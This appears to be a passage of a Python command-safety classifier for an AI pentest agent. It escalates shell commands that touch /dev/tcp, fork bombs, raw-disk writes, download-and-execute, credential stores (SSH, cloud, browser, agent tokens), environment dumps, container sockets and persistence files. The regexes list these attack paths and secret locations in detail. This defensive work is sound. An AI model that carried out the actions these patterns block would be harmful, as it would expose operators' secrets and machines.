    hits = list(_DEV_TCP_FULL.finditer(command))
    if not hits:
        acc.add("network-exfil", "/dev/tcp destination cannot be determined statically", "net-dev-tcp-dynamic")
        return
    for m in hits:
        host = m.group(2)
        for _ in range(3):
            mv = _VAR_REF.search(host)
            if not mv:
                break
            vals = env.get(mv.group(1) or mv.group(2)) or set()
            if len(vals) != 1:
                break
            host = host[:mv.start()] + next(iter(vals)) + host[mv.end():]
        if "$" in host or "__SUBST__" in host or "`" in host or not host:
            acc.add("network-exfil", f"/dev/tcp destination host cannot be determined statically ({m.group(0)[:60]})",
                    "net-dev-tcp-dynamic")
            return


def _record_redirect_download(argv: list[str], acc: _Acc, depth: int, platform: str) -> None:
    """`curl URL > x.sh` / `wget -qO- URL >> x`: the redirect target is a file this command downloaded (the
    -o / -O forms are recorded by windows_policy.native_hook). Enables download bookkeeping for POSIX too."""
    from . import windows_policy as _wp

    st = _wp._state(acc)
    eff = _strip_wrappers(list(argv), _Acc(), {"depth": depth, "platform": platform}) or []
    if not eff or _base(eff[0]) not in _FETCHERS:
        return
    for k, a in enumerate(argv):
        if re.fullmatch(r"\d?>>?", a) and k + 1 < len(argv):
            st.downloads.add(_basename_of(argv[k + 1]))
        elif re.fullmatch(r"\d?>>?\S+", a):
            st.downloads.add(_basename_of(re.sub(r"^\d?>>?", "", a)))


def _classify_text(command: str, acc: _Acc, depth: int, platform: str) -> None:
    if depth > _MAX_DEPTH:
        acc.add("unparseable", "command nesting too deep to inspect")
        return
    from . import script_scan as _ss
    from . import windows_policy as _wp

    if command.startswith(_PS_WRAP):  # run_powershell's gate text: judge the rest as PowerShell
        _wp.classify_wrapped_into(command[len(_PS_WRAP):], acc, depth)
        return
    if platform.startswith("win"):
        _wp.credential_hits(command, acc)
    command = _ss.normalize_windows_paths(command)
    if "<<" in command:
        sp = _ss.split_command(command)
        for job in sp.jobs:
            _classify_job(job, acc, depth + 1, platform)
        command = sp.shell
    for rx in _FORK_BOMB:
        if rx.search(command):
            acc.add("destructive", "fork bomb")
    if _RAW_DEVICE_WRITE.search(command):
        acc.add("destructive", "redirects output onto a raw disk device")
    if _IEX_DOWNLOAD.search(command):  # `iex (iwr …)` — the parens split it into two segments below
        acc.add("remote-exec", "Invoke-Expression of downloaded / dynamic content")
    if _DEV_TCP.search(command):
        _dev_tcp(command, acc)
    try:
        segs, subs = _lex(command)
    except _ParseError as exc:
        acc.add("unparseable", f"command could not be parsed safely ({exc})")
        return
    subst_fetch = False
    for s in subs:
        _classify_text(s, acc, depth + 1, platform)
        try:
            first = _split_argv(s.strip())[:1]
        except _ParseError:
            first = []
        if first and _base(first[0]) in _FETCHERS:
            subst_fetch = True
    fetch_in_pipeline: dict[int, bool] = {}
    env: dict[str, str | None] = {}  # NAME=literal assignments seen earlier in THIS command text (None = unknown)
    for seg in segs:
        try:
            argv = _split_argv(seg.text)
        except _ParseError as exc:
            acc.add("unparseable", f"command could not be parsed safely ({exc})")
            continue
        argv = _apply_env(argv, env)
        _record_redirect_download(argv, acc, depth, platform)
        ctx = {
            "depth": depth,
            "platform": platform,
            "piped": seg.piped,
            "piped_from_fetch": seg.piped and fetch_in_pipeline.get(seg.pipeline, False),
            "subst_fetch": subst_fetch,
        }
        _classify_argv(argv, acc, ctx)
        # remember whether a downloader feeds this pipeline (look through wrappers like sudo/env)
        scratch = _Acc()
        eff = _strip_wrappers(list(argv), scratch, {"depth": depth, "platform": platform}) or []
        if eff and _base(eff[0]) in _FETCHERS:
            fetch_in_pipeline[seg.pipeline] = True


_HOST_SHELL: str | None = None


def host_shell() -> str:
    """The shell ``run_shell`` uses on THIS host: bash when on PATH (Git Bash on Windows), else cmd.exe on
    Windows (``subprocess`` ``shell=True`` — sandbox.LocalExecutor.spawn) and sh elsewhere."""
    global _HOST_SHELL
    if _HOST_SHELL is None:
        import os
        import shutil

        _HOST_SHELL = "cmd" if os.name == "nt" and not shutil.which("bash") else "bash"
    return _HOST_SHELL


# ---- host-level rules over the raw command text (every shell): the operator's credential stores and
# persistence on the operator's machine. Text-level on purpose: the same paths matter whether bash, cmd,
# PowerShell or inline python touches them.
_B = r"(?:^|[\s'\"=~/\\(:])"  # a path component boundary
_CRED_AGENT_CLI = re.compile(_B + r"\.(?:claude|codex|copilot)(?:[\\/]|\.json\b|['\"\s;&|)]|$)", re.I)
_CRED_SSH = re.compile(_B + r"\.ssh(?:[\\/]|['\"\s;&|)]|$)", re.I)
_CRED_SONATA = re.compile(r"\bsecret\.key\b|" + _B + r"\.sonata[\\/](?!pentests(?:[\\/]|$))", re.I)
# The operator's HOME (any shell / OS spelling) followed by a path separator.
_HOME_PFX = (r"(?:~|\$HOME|\$\{HOME\}|%USERPROFILE%|\$env:USERPROFILE|/home/[^/\s'\"]+|/root|/Users/[^/\s'\"]+|"
             r"(?:/mnt)?/[a-z]/Users/[^/\s'\"]+|[a-z]:[\\/]+Users[\\/]+[^\\/\s'\"]+)[\\/]+")
# sonata's own credential locations beyond the data dir: the Claude token file and its config directory.
_CRED_SONATA_EXTRA = re.compile(
    r"\$\{?SONATA_CLAUDE_TOKEN_FILE\b|%SONATA_CLAUDE_TOKEN_FILE%|\$env:SONATA_CLAUDE_TOKEN_FILE\b|"
    r"\bSONATA_[A-Z0-9_]*(?:TOKEN|SECRET|PASSWORD)\b|"
    + _HOME_PFX + r"\.config[\\/]+sonata(?:[\\/]|['\"\s;&|)]|$)|\bclaude-token\b", re.I)
# Other operator credential stores: container registries, kubernetes, cloud CLIs, git / package credentials,
# browser profiles (cookies, saved passwords).
_CRED_OPERATOR = re.compile(
    _HOME_PFX + r"(?:\.docker[\\/]+config\.json|\.kube\b|\.aws\b|\.azure\b|\.config[\\/]+(?:gh|gcloud|hub|"
    r"google-chrome|chromium|BraveSoftware|microsoft-edge|op)\b|\.netrc\b|_netrc\b|\.git-credentials\b|\.npmrc\b|"
    r"\.pypirc\b|\.gnupg\b|\.password-store\b|\.mozilla\b|\.vault-token\b|"
    r"AppData[\\/]+(?:Local|Roaming)[\\/]+(?:Google[\\/]+Chrome|Microsoft[\\/]+Edge|Mozilla[\\/]+Firefox|"
    r"BraveSoftware|Microsoft[\\/]+Credentials|Microsoft[\\/]+Protect)|"
    r"Library[\\/]+(?:Application Support[\\/]+(?:Google[\\/]+Chrome|Firefox|Microsoft Edge)|Keychains|Cookies))",
    re.I)
_PROC_ENVIRON = re.compile(r"/proc/(?:self|\d+|\*|\$\$|\$\{?\w+\}?|thread-self)/(?:task/\S+/)?environ\b", re.I)
# Reading an agent runtime's own credential variable (the CLI's env may carry it when its scrub is unavailable).
_RUNTIME_CRED_VAR = re.compile(r"(?:\$\{?|%|\$env:)(?:ANTHROPIC_(?:API_KEY|AUTH_TOKEN)|CLAUDE_CODE_OAUTH_TOKEN|"
                               r"OPENAI_API_KEY|CODEX_API_KEY|COPILOT_GITHUB_TOKEN|GH_TOKEN|GITHUB_TOKEN|"
                               r"CURSOR_API_KEY|SONATA_TOKEN)\b", re.I)
_PS_ENV_DUMP = re.compile(r"(?:\b(?:get-childitem|gci|dir|ls|get-item)\s+(?:-path\s+)?['\"]?env:[\\/]?['\"]?(?:\s|$|[;|)])|"
                          r"\[(?:system\.)?environment\]::getenvironmentvariables\s*\(\s*\))", re.I)
# A container-engine / system control socket (docker.sock, containerd, podman, the Windows docker pipe), a
# `--unix-socket` HTTP client or DOCKER_HOST / CONTAINER_HOST: talks to the engine without its CLI.
_ENGINE_SOCKET = re.compile(
    r"--unix-socket\b|--abstract-unix-socket\b|[\w.-]\.sock\b|\bunix-(?:connect|client):|\bunix://|"
    r"\b(?:DOCKER|CONTAINER|PODMAN)_HOST\b|\bCONTAINERD_ADDRESS\b|//\./pipe/docker_engine|\\\\\.\\pipe\\docker_engine",
    re.I)
_PERSIST_TARGETS = (
    (r"start menu[\\/]+programs[\\/]+startup|shell:(?:common )?startup|\.config[\\/]+autostart|"
     r"library[\\/]+launchagents", "persistence", "writes into an autostart / startup folder",
     "persist-startup-folder"),
    (r"\.(?:bashrc|bash_profile|bash_login|zshrc|zprofile|zshenv|zlogin|kshrc|cshrc|tcshrc)\b|"
     r"(?<![\w.])\.profile\b|config\.fish\b", "persistence", "writes into a shell start-up file",
     "persist-shell-rc"),
    (r"authorized_keys2?\b", "persistence", "writes an SSH authorized_keys file", "persist-authorized-keys"),
    (r"(?:windows)?powershell[\\/]+\S*profile\.ps1|\$profile\b", "persistence",
     "writes a PowerShell profile", "persist-ps-profile"),
)
# a write verb whose (last) operand / target is on the same simple command
_WRITE_VERB = (r"(?:>>?|\btee\b(?:\s+-a)?|\b(?:cp|mv|install|ln|copy|xcopy|robocopy|move|copy-item|move-item|cpi|"
               r"mi|set-content|add-content|out-file|sc|ac|new-item)\b[^;&|\n]*?|"
               r"\[(?:system\.)?io\.file\]::(?:write|append)\w*\s*\([^)]*?|"
               r"\bopen\s*\([^)]*?)")
_GIT_CONFIG_GLOBAL = re.compile(r"\bgit(?:\.exe)?\s+(?:-c\s+\S+\s+)*config\b(?=[^;&|\n]*--(?:global|system)\b)"
                                r"(?![^;&|\n]*(?:--get\b|--get-all\b|--get-regexp\b|--list\b|\s-l\b))", re.I)
_CMD_FOR_EXEC = re.compile(r"\bfor\s+/f\b[^\n]*?\bin\s*\(\s*['`\"][^)]*\)\s*do\s+@?\s*%%?~?[a-z]\b", re.I)


def _data_dir_rx() -> re.Pattern | None:
    """The sonata data directory as it appears in a command (either slash style), minus its pentests/ tree."""
    try:
        from . import db as _db

        d = str(_db.default_db_path().resolve().parent)
    except Exception:  # noqa: BLE001
        return None
    parts = [re.escape(p) for p in re.split(r"[\\/]+", d) if p]
    if len(parts) < 2:
        return None
    return re.compile(r"[\\/]+".join(parts) + r"(?![\\/]+pentests\b)(?:[\\/]|['\"\s;&|]|$)", re.I)


def _token_file_rx() -> re.Pattern | None:
    """The configured Claude token file path (SONATA_CLAUDE_TOKEN_FILE, resolved), either slash style."""
    try:
        import os

        from . import envguard

        raw = (envguard.getenv("SONATA_CLAUDE_TOKEN_FILE") or "").strip()
        if not raw:
            return None
        variants = {raw, os.path.expanduser(raw)}
        try:
            from pathlib import Path

            variants.add(str(Path(raw).expanduser().resolve()))
        except Exception:  # noqa: BLE001
            pass
    except Exception:  # noqa: BLE001
        return None
    alts = []
    for v in variants:
        parts = [re.escape(p) for p in re.split(r"[\\/]+", v) if p]
        if len(parts) >= 2:
            alts.append(r"[\\/]+".join(parts))
    return re.compile("(?:" + "|".join(alts) + r")(?:['\"\s;&|)]|$)", re.I) if alts else None


def _host_rules(command: str, acc: _Acc) -> None:
    text = command.replace("\\\\", "\\")
    if _CRED_AGENT_CLI.search(text):
        acc.add("credential-access", "touches an agent CLI credential store (~/.claude, ~/.codex, ~/.copilot) "
                "on the operator's machine", "cred-agent-cli-store")
    if _CRED_SSH.search(text):
        acc.add("credential-access", "touches the operator's SSH keys / config (~/.ssh)", "cred-ssh-keys")
    dd = _data_dir_rx()
    tf = _token_file_rx()
    if _CRED_SONATA.search(text) or _CRED_SONATA_EXTRA.search(text) or (dd is not None and dd.search(text)) or \
            (tf is not None and tf.search(text)):
        acc.add("credential-access", "touches sonata's own data (database / secret key / Claude token file)",
                "cred-sonata-store")
    if _CRED_OPERATOR.search(text):
        acc.add("credential-access", "touches the operator's cloud / registry / browser / developer credential "
                "stores (~/.docker/config.json, ~/.kube, ~/.aws, ~/.config/gh, ~/.netrc, browser profiles, ...)",
                "cred-operator-secrets")
    if _PROC_ENVIRON.search(text) or _PS_ENV_DUMP.search(text) or _RUNTIME_CRED_VAR.search(text):
        acc.add("credential-access", "dumps the environment (/proc/*/environ, env:) - it can hold tokens / keys",
                "cred-env-dump")
    if _ENGINE_SOCKET.search(text):
        acc.add("privilege", "talks to a container-engine / system socket (docker.sock, --unix-socket, DOCKER_HOST) "
                "- full control of the operator's containers", "priv-container-socket")
    for pat, cat, why, rid in _PERSIST_TARGETS:
        if re.search(_WRITE_VERB + r"\s*['\"]?[^;&|\n]*?(?:" + pat + ")", text, re.I):
            acc.add(cat, why, rid)
    if _GIT_CONFIG_GLOBAL.search(text):
        acc.add("persistence", "changes git config --global / --system (hooks, ssh command, aliases run code)",
                "persist-git-config-global")
    if _CMD_FOR_EXEC.search(text):
        acc.add("unparseable", "cmd for /f runs each line of a command's output as a command",
                "dyn-cmd-for-exec")


def _run(fn, command: object) -> Verdict:
    acc = _Acc()
    try:
        if not isinstance(command, str):
            raise TypeError("command must be a string")
        if "\x00" in command:
            acc.add("unparseable", "command contains NUL bytes")
        else:
            fn(command, acc)
            _host_rules(command, acc)
    except Exception as exc:  # noqa: BLE001 — a classifier bug must fail closed, not open
        acc.add("unparseable", f"command classifier error ({type(exc).__name__}); review manually")
    return acc.verdict()


def classify(command: str, *, platform: str | None = None, shell: str | None = None) -> Verdict:
    """Classify ``command``: ``allow`` or ``escalate`` (with operator-facing reasons and a category).

    ``platform`` (defaults to ``sys.platform``) only changes Windows-specific judgements such as a bare
    ``format`` command. ``shell``: ``bash`` (POSIX syntax), ``cmd`` or ``powershell``; by default bash, except
    that with no explicit ``platform`` on a Windows host without bash it is cmd.exe (what run_shell executes
    there). Text starting with ``powershell -Command `` (run_powershell's gate text) is judged as PowerShell.
    Never raises: internal errors escalate.
    """
    plat = (platform or sys.platform).lower()
    sh = (shell or ("bash" if platform else host_shell())).lower()
    if sh in ("powershell", "pwsh"):
        return classify_powershell(command)
    if sh == "cmd":
        return classify_cmd(command)
    return _run(lambda c, acc: _classify_text(c, acc, 0, plat), command)


def classify_powershell(command: str) -> Verdict:
    """Classify PowerShell source text (the ``run_powershell`` tool). See :mod:`app.windows_policy`."""
    from . import windows_policy as _wp

    return _run(lambda c, acc: _wp.classify_ps_into(c, acc, 0), command)


def classify_cmd(command: str) -> Verdict:
    """Classify cmd.exe command text (``cmd /c …``; ``run_shell`` on a Windows host without bash)."""
    from . import windows_policy as _wp

    return _run(lambda c, acc: _wp.classify_cmd_into(c, acc, 0), command)


# --------------------------------------------------------------------------------------------------
# Starting a local copy of a web application (not a harm to the operator's box — a WASTE): validators kept
# launching the target's own app (`python app.py`, `flask run --port 5055`) to "prove" findings, then were denied
# by scope for its loopback port 6+ times each. The gate (claude_adapter._escalation_reason) adds a clause for
# this only when the engagement HAS an in-scope target and is not a CTF; this helper only recognizes the launch.
# --------------------------------------------------------------------------------------------------
LOCAL_APP_RULE_ID = "local-target-copy"
_LOCAL_APP_SERVER = re.compile(
    r"(?:^|[\s;&|(`'\"])(?:"
    r"(?:\S*[\\/])?python[0-9.]*(?:\.exe)?\s+(?:-[A-Za-z]+\s+)*-m\s+flask\b[^;&|\n]*\brun\b|"
    r"(?<![\w-]\s)(?<![\w-])(?:\S*[\\/])?flask\s+(?:--app\s+\S+\s+)?run\b(?!\.)|"
    r"(?:\S*[\\/])?python[0-9.]*(?:\.exe)?\s+(?:-[A-Za-z]+\s+)*(?:\S*[\\/])?(?:app|server|main|wsgi|run|application)"
    r"\.py\b(?!\s+(?:-h|--help|--version)\b)|"
    r"(?:\S*[\\/])?python[0-9.]*(?:\.exe)?\s+(?:\S*[\\/])?manage\.py\s+runserver\b|"
    r"(?:\S*[\\/])?(?:uvicorn|gunicorn|hypercorn|daphne|waitress-serve)\s|"
    r"\bphp\s+-S\s|\b(?:bin/)?rails\s+s(?:erver)?\b|\bnpm\s+(?:start|run\s+(?:dev|start|serve))\b|"
    r"\bnode\s+(?:\S*[\\/])?(?:server|app|index)\.js\b)", re.I)


def local_app_launch(command: str | None) -> str:
    """The web-app server launch in a shell command (`python app.py`, `flask run`, `uvicorn …`, `npm start`, …),
    or ''. Heredoc bodies / inline scripts should be stripped by the caller (script_scan.shell_texts)."""
    m = _LOCAL_APP_SERVER.search(str(command or ""))
    return m.group(0).strip(" ;&|(`'\"") if m else ""


LOCAL_COPY_HINT = (
    "Do NOT start or run a local copy of the target application (python app.py, flask run, a copied app on "
    "another port): it is not the target, its loopback port is out of scope, and its output is not evidence. "
    "Validate against the in-scope target, or record the finding as needs-info with what would prove it.")


# --------------------------------------------------------------------------------------------------
# File operands of a shell command (for file_guard.shell_verdicts: reads / writes OUTSIDE the pentest workspace).
# Deliberately narrow: only obvious file programs, only operands that LOOK like a path that can leave the
# workspace (absolute, ~, $HOME, a drive letter, or containing ..). Relative names stay in the workspace.
# --------------------------------------------------------------------------------------------------
_READ_PROGS = frozenset({"cat", "tac", "less", "more", "head", "tail", "nl", "strings", "xxd", "od", "hexdump",
                         "base64", "base32", "md5sum", "sha1sum", "sha256sum", "sha512sum", "wc", "sort", "uniq",
                         "cut", "diff", "cmp", "jq", "yq", "bat", "batcat", "file", "zcat", "zless", "bzcat",
                         "xzcat", "column", "iconv", "openssl", "type", "get-content", "gc", "select-string"})
_GREP_PROGS = frozenset({"grep", "egrep", "fgrep", "rg", "ag", "ack", "zgrep"})
_ARCHIVE_PROGS = frozenset({"tar", "zip", "unzip", "7z", "7za", "gzip", "gunzip", "bzip2", "bunzip2", "xz", "unxz",
                            "zstd", "rar", "unrar", "cpio"})
_COPY_PROGS = frozenset({"cp", "mv", "install", "rsync", "scp", "ln", "copy-item", "cpi", "move-item", "mi"})
_WRITE_PROGS = frozenset({"tee", "touch", "mkdir", "rm", "rmdir", "unlink", "shred", "truncate", "chmod", "chown",
                          "chgrp", "set-content", "add-content", "out-file", "remove-item", "ri", "new-item"})
# option → (takes a value, the value is a write)
_PATH_OPTS: dict[str, dict[str, bool]] = {
    "curl": {"-o": True, "--output": True, "-T": False, "--upload-file": False, "-K": False, "--config": False,
             "-b": False, "--cookie": False, "-c": True, "--cookie-jar": True, "-E": False, "--cert": False,
             "--key": False},
    "wget": {"-O": True, "--output-document": True, "-o": True, "--output-file": True, "-i": False,
             "--input-file": False, "-P": True, "--directory-prefix": True, "--post-file": False,
             "--body-file": False, "--load-cookies": False, "--save-cookies": True},
    "nmap": {"-iL": False, "-oN": True, "-oX": True, "-oG": True, "-oA": True, "-oS": True},
    "tar": {"-C": True, "--directory": True, "-f": False, "--file": False, "-T": False, "--files-from": False},
    "unzip": {"-d": True},
    "ssh": {"-i": False, "-F": False},
    "scp": {"-i": False, "-F": False},
    "rsync": {"-e": False},
    "sqlmap": {"-r": False, "--output-dir": True},
    "ffuf": {"-w": False, "-o": True, "-request": False},
    "gobuster": {"-w": False, "-o": True},
    "hydra": {"-L": False, "-P": False, "-C": False, "-o": True},
    "openssl": {"-in": False, "-out": True, "-inkey": False},
}
_PATHISH = re.compile(r"^(?:/|~|\$\{?HOME\b|\$\{?[A-Z_][A-Z0-9_]*\}?(?:[\\/]|$)|%[A-Za-z_]+%|\$env:|[A-Za-z]:[\\/]|"
                      r"\.\.(?:[\\/]|$))|[\\/]\.\.(?:[\\/]|$)")  # a bare $VAR: resolved (it may name a file)
_REMOTE_SPEC = re.compile(r"^[^/\\:]+:(?![\\/])|^[^/\\]+@[^/\\]+:")  # scp / rsync host:path (not C:\…)


def _pathish(tok: str) -> bool:
    t = tok.strip().strip("'\"")
    if not t or "://" in t or "__SUBST__" in t or _REMOTE_SPEC.match(t):
        return False
    return bool(_PATHISH.search(t))


def _redirect_ops(argv: list[str]) -> tuple[list[str], list[tuple[str, bool]]]:
    """Split shell redirections off an argv: (remaining argv, [(path, is_write)])."""
    rest: list[str] = []
    out: list[tuple[str, bool]] = []
    k = 0
    while k < len(argv):
        a = argv[k]
        m = re.fullmatch(r"(\d*|&)(>>?|<)(.*)", a)
        if m and not m.group(3).startswith("&") and not (m.group(3) == "" and k + 1 >= len(argv)):
            target = m.group(3) or argv[k + 1]
            if not m.group(3):
                k += 1
            if not target.startswith("&"):
                out.append((target, m.group(2) != "<"))
            k += 1
            continue
        rest.append(a)
        k += 1
    return rest, out


def _argv_file_ops(prog: str, args: list[str]) -> list[tuple[str, bool]]:
    ops: list[tuple[str, bool]] = []
    opts = _PATH_OPTS.get(prog, {})
    pos: list[str] = []
    k = 0
    while k < len(args):
        a = args[k]
        key = a.split("=", 1)[0]
        if key in opts:
            if "=" in a:
                ops.append((a.split("=", 1)[1], opts[key]))
            elif k + 1 < len(args):
                ops.append((args[k + 1], opts[key]))
                k += 1
            k += 1
            continue
        attached = next((o for o in opts if o.startswith("-") and not o.startswith("--") and len(o) == 2
                         and a.startswith(o) and len(a) > 2 and not a.startswith("--")), None)
        if attached and prog in ("tar", "curl", "wget") and _pathish(a[2:]):
            ops.append((a[2:], opts[attached]))
        elif prog in ("curl",) and a.startswith(("-d", "--data", "-F", "--form")) or (k > 0 and args[k - 1] in (
                "-d", "--data", "--data-binary", "--data-raw", "--data-urlencode", "-F", "--form")):
            for m in re.finditer(r"@([^;,\s]+)", a):  # curl -d @file / -F x=@file: uploads a local file
                ops.append((m.group(1), False))
        elif prog == "7z" and a.startswith("-o") and len(a) > 2:
            ops.append((a[2:], True))
        elif prog == "dd" and a.lower().startswith(("if=", "of=")):
            ops.append((a[3:], a.lower().startswith("of=")))
        elif not a.startswith("-") or a == "-":
            pos.append(a)
        k += 1
    if prog in _GREP_PROGS:
        pat_given = any(x in ("-e", "-f", "--regexp", "--file") or x.startswith(("--regexp=", "--file="))
                        for x in args)
        pos = pos if pat_given else pos[1:]
        ops += [(p, False) for p in pos]
    elif prog == "find":
        starts = []
        for a in args:
            if a.startswith("-") or a in ("(", "!", ")"):
                break
            starts.append(a)
        ops += [(p, False) for p in starts]
    elif prog in ("sed", "awk", "gawk", "mawk"):
        script_given = any(x in ("-e", "-f", "--expression", "--file") for x in args)
        files = pos if script_given else pos[1:]
        in_place = prog == "sed" and any(x == "--in-place" or re.fullmatch(r"-[a-zA-Z]*i\S*", x) for x in args)
        ops += [(p, in_place) for p in files]
    elif prog in _READ_PROGS:
        ops += [(p, False) for p in pos]
    elif prog in _COPY_PROGS:
        if pos:
            ops += [(p, prog in ("mv", "move-item", "mi")) for p in pos[:-1]] + [(pos[-1], True)]
    elif prog in _WRITE_PROGS:
        ops += [(p, True) for p in pos if not re.fullmatch(r"[0-7]{3,4}|[ugoa]*[+=-][rwxXst]+|\d+[kKmMgG]?", p)
                or prog not in ("chmod", "truncate")]
    elif prog in _ARCHIVE_PROGS:
        ops += [(p, False) for p in pos if not re.fullmatch(r"[a-zA-Z]+", p) or prog != "7z"]
    return ops


def file_operands(command: str, *, depth: int = 0) -> list[tuple[str, bool]]:
    """[(path, is_write)] of the obvious file operands in a POSIX shell command that could leave the workspace
    (see the section comment). Never raises; an unparseable command yields what could be read (the policy
    classifier escalates the rest)."""
    from . import script_scan as _ss

    out: list[tuple[str, bool]] = []
    if depth > _MAX_DEPTH or not isinstance(command, str) or not command.strip():
        return out
    try:
        texts = _ss.shell_texts(command)
    except Exception:  # noqa: BLE001
        texts = [command]
    for text in texts:
        try:
            segs, subs = _lex(_ss.normalize_windows_paths(text))
        except Exception:  # noqa: BLE001
            continue
        for sub in subs:
            out += file_operands(sub, depth=depth + 1)
        env: dict[str, str | None] = {}
        for seg in segs:
            try:
                argv = _apply_env(_split_argv(seg.text), env)
            except Exception:  # noqa: BLE001
                continue
            argv, redirs = _redirect_ops(argv)
            out += redirs
            try:
                eff = _strip_wrappers(list(argv), _Acc(), {"depth": depth, "platform": "linux"}) or []
            except Exception:  # noqa: BLE001
                eff = []
            if not eff:
                continue
            prog, args = _base(eff[0]), eff[1:]
            if prog in _SHELLS:
                for k, a in enumerate(args):
                    if re.fullmatch(r"-[a-zA-Z]*c[a-zA-Z]*", a) and k + 1 < len(args):
                        out += file_operands(args[k + 1], depth=depth + 1)
                        break
                continue
            if prog == "find":
                for k, a in enumerate(args):
                    if a in ("-exec", "-execdir", "-ok", "-okdir"):
                        inner = []
                        for b in args[k + 1:]:
                            if b in (";", "\\;", "+"):
                                break
                            inner.append(b)
                        if inner:
                            out += [(p, w) for p, w in _argv_file_ops(_base(inner[0]), inner[1:]) if p != "{}"]
            out += _argv_file_ops(prog, args)
    return [(p.strip().strip("'\""), w) for p, w in out if _pathish(p)]
